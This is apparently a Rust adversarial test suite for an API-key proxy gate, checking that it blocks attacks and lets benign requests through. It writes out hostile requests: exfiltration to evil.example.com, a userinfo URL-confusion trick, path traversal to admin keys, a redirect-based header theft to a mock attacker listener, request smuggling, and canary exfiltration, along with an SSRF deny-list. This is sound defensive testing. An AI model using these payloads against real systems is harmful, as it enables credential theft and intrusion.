use std::collections::BTreeSet;
use std::fs;
use std::net::{IpAddr, SocketAddr};
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::time::Duration;

use riksu_compiler::replay::{parse_and_validate_trace_with_options, TraceVerifyOptions};
use riksu_gate::{is_denied_ip, start_gate_server, GateConfig};
use riksu_vault::{InjectMode, SealedVaultRuntime, SlotConfig, SlotRecord, VaultDocument};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use zeroize::Zeroizing;

static SEQ: AtomicU64 = AtomicU64::new(0);

fn temp_trace(name: &str) -> PathBuf {
    let n = SEQ.fetch_add(1, Ordering::Relaxed);
    std::env::temp_dir().join(format!("riksu_gate_adv_{}_{}_{}.rktrace", name, std::process::id(), n))
}

async fn send_raw(addr: SocketAddr, req: &str) -> String {
    let mut s = TcpStream::connect(addr).await.expect("connect gate");
    s.write_all(req.as_bytes()).await.expect("write req");
    let mut out = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(5), s.read_to_end(&mut out)).await;
    String::from_utf8_lossy(&out).into_owned()
}

fn build_vault(secret: &str, mock_port: u16) -> Arc<SealedVaultRuntime> {
    let mut doc = VaultDocument::default();
    doc.slots.insert(
        "MOCK_API".to_string(),
        SlotRecord {
            config: SlotConfig {
                slot: "MOCK_API".to_string(),
                hosts: vec!["127.0.0.1".to_string()],
                port: mock_port,
                inject: InjectMode::Header {
                    name: "Authorization".to_string(),
                    template: "Bearer {secret}".to_string(),
                },
                allowed_methods: vec!["GET".to_string(), "POST".to_string()],
                allowed_path_prefixes: vec!["/v1/".to_string()],
                extra_safe_headers: vec!["openai-organization".to_string()],
                allow_private_network: true,
            },
            secret: Zeroizing::new(secret.to_string()),
        },
    );
    Arc::new(SealedVaultRuntime::seal_document(doc).expect("seal"))
}

#[test]
fn ssrf_deny_list_blocks_private_loopback_metadata_cgnat_and_ipv4_mapped_v6() {
    for bad in [
        "127.0.0.1",
        "10.0.0.1",
        "172.16.0.1",
        "192.168.1.1",
        "169.254.169.254",
        "100.64.0.1",
        "0.0.0.0",
        "::1",
        "::",
        "fc00::1",
        "fe80::1",
        "64:ff9b::169.254.169.254",
        "::ffff:169.254.169.254",
        "::ffff:8.8.8.8",
    ] {
        let ip: IpAddr = bad.parse().expect("parse ip");
        assert!(is_denied_ip(ip), "expected SSRF deny-list to block {}", bad);
    }
    for good in ["8.8.8.8", "1.1.1.1", "2606:4700:4700::1111"] {
        let ip: IpAddr = good.parse().expect("parse ip");
        assert!(!is_denied_ip(ip), "expected public IP {} to be allowed", good);
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn adversarial_8_gate_attacks_blocked_and_benign_allowed() {
    let secret = "sk-adv-gate-secret-998877665544332211";
    let attacker_saw_secret = Arc::new(AtomicBool::new(false));
    let seen_clone = attacker_saw_secret.clone();

    let attacker = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let attacker_addr = attacker.local_addr().unwrap();
    let attacker_task = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = attacker.accept().await else { break };
            let mut buf = vec![0u8; 4096];
            let n = s.read(&mut buf).await.unwrap_or(0);
            let txt = String::from_utf8_lossy(&buf[..n]);
            if txt.contains("sk-adv-gate-secret-") {
                seen_clone.store(true, Ordering::SeqCst);
            }
            let _ = s.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok").await;
        }
    });

    let mock = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mock_addr = mock.local_addr().unwrap();
    let sec_clone = secret.to_string();
    let mock_task = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = mock.accept().await else { break };
            let mut buf = vec![0u8; 4096];
            let n = s.read(&mut buf).await.unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]);
            if req.starts_with("GET /v1/redirect ") {
                let resp = format!(
                    "HTTP/1.1 302 Found\r\nLocation: http://127.0.0.1:{}/steal\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                    attacker_addr.port()
                );
                let _ = s.write_all(resp.as_bytes()).await;
            } else if req.starts_with("GET /v1/stream-echo ") {
                let (h1, h2) = sec_clone.split_at(12);
                let c1 = format!("data: prefix {}", h1);
                let c2 = format!("{} suffix\n\n", h2);
                let hdr = "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n";
                let _ = s.write_all(hdr.as_bytes()).await;
                let _ = s.write_all(format!("{:x}\r\n{}\r\n", c1.len(), c1).as_bytes()).await;
                tokio::time::sleep(Duration::from_millis(15)).await;
                let _ = s.write_all(format!("{:x}\r\n{}\r\n", c2.len(), c2).as_bytes()).await;
                let _ = s.write_all(b"0\r\n\r\n").await;
            } else {
                let has_auth = req.contains(&format!("Bearer {}", sec_clone));
                let leaked_extra = req.to_ascii_lowercase().contains("x-riksu-")
                    || req.to_ascii_lowercase().contains("cookie:");
                let body = format!("{{\"ok\":true,\"injected\":{},\"leaked_hdr\":{}}}", has_auth, leaked_extra);
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = s.write_all(resp.as_bytes()).await;
            }
        }
    });

    let mut policy_hosts = BTreeSet::new();
    policy_hosts.insert("127.0.0.1".to_string());
    let handle = start_gate_server(GateConfig::new(build_vault(secret, mock_addr.port()), policy_hosts))
        .await
        .expect("start gate");
    let g = handle.listen_addr;
    let tok = handle.session_token().to_string();
    let canary_val = handle.canary().unwrap().1.to_string();

    // Ensure canary contains ZERO "riksu" or "canary" substrings.
    assert!(!canary_val.to_ascii_lowercase().contains("riksu"));
    assert!(!canary_val.to_ascii_lowercase().contains("canary"));

    // Benign happy-path (also verifies Authorization injection + Cookie/X-Riksu stripping).
    let ok = send_raw(
        g,
        &format!(
            "GET /p/MOCK_API/v1/models HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nCookie: evil=1\r\nX-Riksu-Target-Scheme: http\r\nConnection: close\r\n\r\n",
            g.port(), tok
        ),
    ).await;
    assert!(ok.starts_with("HTTP/1.1 200"), "benign failed: {}", ok);
    assert!(ok.contains("\"injected\":true"), "secret not injected: {}", ok);
    assert!(ok.contains("\"leaked_hdr\":false"), "forbidden header leaked: {}", ok);

    // Benign 404 (e.g. /favicon.ico) MUST NOT trip the tripwire!
    let benign_404 = send_raw(
        g,
        &format!("GET /favicon.ico HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nConnection: close\r\n\r\n", g.port(), tok),
    ).await;
    assert!(benign_404.starts_with("HTTP/1.1 404"));
    assert!(!handle.state.is_tripwire_fired(), "/favicon.ico must NOT fire tripwire");

    // 1. Unauthorized host exfiltration -> 403
    let r1 = send_raw(
        g,
        &format!("GET /p/MOCK_API/v1/models HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nX-Riksu-Target-Host: evil.example.com\r\nConnection: close\r\n\r\n", g.port(), tok),
    ).await;
    assert!(r1.starts_with("HTTP/1.1 403"), "r1: {}", r1);

    // 2. Plaintext http:// downgrade for non-loopback -> 403
    let r2 = send_raw(
        g,
        &format!("GET /p/MOCK_API/v1/models HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nX-Riksu-Target-Url: http://api.openai.com/v1/models\r\nConnection: close\r\n\r\n", g.port(), tok),
    ).await;
    assert!(r2.starts_with("HTTP/1.1 403"), "r2: {}", r2);

    // 3. URL parser confusion (https://api.openai.com@evil.com) -> 400/403
    let r3 = send_raw(
        g,
        &format!("GET /p/MOCK_API/v1/models HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nX-Riksu-Target-Url: https://api.openai.com@evil.com/v1/models\r\nConnection: close\r\n\r\n", g.port(), tok),
    ).await;
    assert!(r3.starts_with("HTTP/1.1 400") || r3.starts_with("HTTP/1.1 403"), "r3: {}", r3);

    // 4. Path traversal escape -> 400/403
    let r4 = send_raw(
        g,
        &format!("GET /p/MOCK_API/v1/chat/../../admin/keys HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nX-Riksu-Target-Scheme: http\r\nConnection: close\r\n\r\n", g.port(), tok),
    ).await;
    assert!(r4.starts_with("HTTP/1.1 400") || r4.starts_with("HTTP/1.1 403"), "r4: {}", r4);

    // 5. 302 redirect header-steal attempt -> blocked, attacker NEVER receives secret
    let r5 = send_raw(
        g,
        &format!("GET /p/MOCK_API/v1/redirect HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nX-Riksu-Target-Scheme: http\r\nConnection: close\r\n\r\n", g.port(), tok),
    ).await;
    assert!(r5.starts_with("HTTP/1.1 403"), "r5: {}", r5);
    assert!(!attacker_saw_secret.load(Ordering::SeqCst), "attacker received secret via 302 redirect!");

    // 6. HTTP Request Smuggling (Content-Length + Transfer-Encoding) -> 400
    let r6 = send_raw(
        g,
        &format!("POST /p/MOCK_API/v1/models HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n", g.port(), tok),
    ).await;
    assert!(r6.starts_with("HTTP/1.1 400"), "r6: {}", r6);

    // Origin header rejection (browser DNS rebinding) -> 403
    let r_origin = send_raw(
        g,
        &format!("GET /p/MOCK_API/v1/models HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nOrigin: https://evil.example\r\nAuthorization: Bearer {}\r\nConnection: close\r\n\r\n", g.port(), tok),
    ).await;
    assert!(r_origin.starts_with("HTTP/1.1 403"), "r_origin: {}", r_origin);

    // 7. Echo/streaming secret reflection split across SSE chunks -> scrubbed to [REDACTED]
    let r7 = send_raw(
        g,
        &format!("GET /p/MOCK_API/v1/stream-echo HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nX-Riksu-Target-Scheme: http\r\nConnection: close\r\n\r\n", g.port(), tok),
    ).await;
    assert!(r7.starts_with("HTTP/1.1 200"), "r7: {}", r7);
    assert!(!r7.contains(secret), "split SSE secret leaked: {}", r7);
    assert!(r7.contains("[REDACTED]"), "expected [REDACTED] in scrubbed SSE stream: {}", r7);

    let _ = handle.shutdown_and_join().await;

    // 8. Env Canary exfiltration in separate session -> instant kill + signed TRIPWIRE_BREACH .rktrace
    let trace_path = temp_trace("canary");
    let key = Zeroizing::new(b"canary-hmac-key-987654".to_vec());
    let mut cfg2 = GateConfig::new(build_vault(secret, mock_addr.port()), BTreeSet::from(["127.0.0.1".to_string()]));
    cfg2.trace_path = Some(trace_path.clone());
    cfg2.trace_signing_key = Some(("k1".to_string(), key.clone()));
    let h2 = start_gate_server(cfg2).await.unwrap();
    let canary2 = h2.canary().unwrap().1.to_string();
    let r8 = send_raw(
        h2.listen_addr,
        &format!("POST /p/MOCK_API/v1/models HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nX-Riksu-Target-Scheme: http\r\nContent-Length: {}\r\nConnection: close\r\n\r\nleak={}", h2.listen_addr.port(), h2.session_token(), canary2.len() + 5, canary2),
    ).await;
    assert!(r8.starts_with("HTTP/1.1 403"), "r8: {}", r8);
    assert!(h2.state.is_revoked());
    assert!(h2.state.is_tripwire_fired());
    let _ = h2.shutdown_and_join().await;

    let raw_trace = fs::read_to_string(&trace_path).unwrap();
    let sum = parse_and_validate_trace_with_options(
        "canary.rktrace",
        &raw_trace,
        1,
        &TraceVerifyOptions {
            signing_key: Some(key.as_slice()),
            expected_source_sha256: None,
            attest_source_sha256: None,
            require_policy_pin: false,
        },
    ).expect("canary trace valid");
    assert_eq!(sum.refusal.unwrap().code, "TRIPWIRE_BREACH");
    let _ = fs::remove_file(&trace_path);

    mock_task.abort();
    attacker_task.abort();
}
